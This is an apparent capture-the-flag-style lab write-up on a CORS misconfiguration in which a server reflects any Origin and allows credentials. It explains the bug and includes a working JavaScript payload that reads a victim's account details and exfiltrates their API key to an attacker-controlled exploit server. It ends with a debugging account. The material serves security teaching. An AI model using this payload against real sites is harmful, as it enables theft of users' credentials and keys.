# Lab 1 — CORS: CORS vulnerability with basic origin reflection

**Level:** Apprentice | **Status:** Solved

## The concept

Normally, JavaScript on one origin can send a cross-origin request just fine — but it can't **read the response**, because of the Same-Origin Policy. CORS response headers are what explicitly punch a hole in that:

- `Access-Control-Allow-Origin` (ACAO) grants a specific origin permission to read the response.
- `Access-Control-Allow-Credentials: true` additionally allows the request to carry cookies cross-origin.

## The vulnerability

The server blindly reflects back **whatever arbitrary `Origin` header is sent** as the ACAO value, instead of checking it against an allow-list.

Confirmed directly in Burp Repeater: sent `GET /accountDetails` with a header `Origin: https://attacker-controlled.net`. The response came back with:

```
Access-Control-Allow-Origin: https://attacker-controlled.net
Access-Control-Allow-Credentials: true
```

Any origin is trusted, and credentials are allowed. That's the whole bug.

## Exploit

A page on the exploit server running:

```html
<script>
fetch('https://YOUR-LAB-ID.web-security-academy.net/accountDetails', {credentials: 'include'})
    .then(r => r.json())
    .then(j => fetch('https://YOUR-EXPLOIT-ID.exploit-server.net/log/' + j.apikey))
    .catch(e => fetch('https://YOUR-EXPLOIT-ID.exploit-server.net/log/error-' + e.message))
</script>
```

Delivered to the victim (the simulated admin):

- the victim's browser sends the request cross-origin **with their own session cookie attached** (allowed by `Access-Control-Allow-Credentials`)
- the lab's over-permissive ACAO lets the JS actually **read the JSON response back** (normally blocked by same-origin policy)
- the admin's API key gets exfiltrated as a GET request to the attacker's own exploit server, retrievable from its Access Log

## Debugging detour: the real bug was a missing `<script>` tag

The Body field was pasted as **bare JavaScript with no `<script>` wrapper tags**. The browser rendered it as inert plain text instead of executing it — the exploit page loaded fine for the victim, but nothing ever fired. Confirmed via the exploit server's Access Log: only a `GET /exploit/` from the victim IP, nothing else, across several delivery attempts.

Diagnosed by checking the real outgoing request in Chrome DevTools' Network tab during a self-test — the Network tab showed only three requests (`exploit`, `accountDetails`, `favicon.ico`), no `/log` request at all, confirming the script genuinely never ran.

A secondary false alarm along the way: the `/log/<key>` request can come back with a non-2xx status (`404`/`421`) in the exploit server's own log — that's irrelevant noise. The exploit server has no real route for that path, but it still receives and logs the request (and the key) regardless of the response code it sends back.

Fixing the Body to actually wrap the script in `<script>...</script>` tags solved it — the very next delivery logged the real admin API key, captured straight from the victim's IP in the Access Log.

## General lesson

The exploit server's Body field executes as the **literal HTTP response body**. Plain JavaScript with no `<script>` tags is just text to the browser, not code to run. Always verify a crafted exploit actually executes client-side (DevTools Network/Console on a self-test) rather than assuming the Access Log's silence means the payload never reached the victim — it might just mean the payload never *ran*.

---

[All CORS labs](./README.md) · [Lab 2 →](./lab-02.md)

